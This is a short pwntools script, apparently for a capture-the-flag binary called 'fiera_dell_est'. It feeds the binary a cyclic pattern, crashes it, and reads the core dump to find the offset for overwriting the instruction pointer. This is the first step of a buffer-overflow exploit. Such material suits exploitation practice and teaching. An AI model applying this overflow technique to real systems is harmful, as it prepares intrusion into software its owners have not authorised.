from pwn import *
exe = context.binary = ELF('fiera_dell_est')

io = process(exe.path)
io.recvuntil(b"bisogno?\n")
io.send(b"due\x00" + cyclic(100))
io.wait()
core = io.corefile
eip = core.eip
log.info("offset = %d", cyclic_find(eip))